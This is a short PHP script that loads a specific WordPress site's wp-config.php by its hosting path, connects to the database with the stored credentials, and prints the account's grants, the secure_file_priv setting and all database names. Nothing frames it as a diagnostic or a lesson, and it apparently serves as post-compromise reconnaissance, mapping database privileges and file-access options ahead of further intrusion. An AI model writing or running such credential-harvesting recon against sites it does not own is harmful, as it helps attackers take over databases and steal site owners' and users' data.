<?php
include "/home/bumilqkl/public_html/wp-config.php";
$m = new mysqli(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME);
if ($m->connect_error) { echo "ERR ".$m->connect_error; exit; }
echo "OK\n";
$r = $m->query("SHOW GRANTS");
while ($x = $r->fetch_row()) echo $x[0]."\n";
echo "PRIV=".($m->query("SELECT @@secure_file_priv")->fetch_row()[0])."\n";
$r = $m->query("SHOW DATABASES");
while ($x = $r->fetch_row()) echo "DB:".$x[0]."\n";
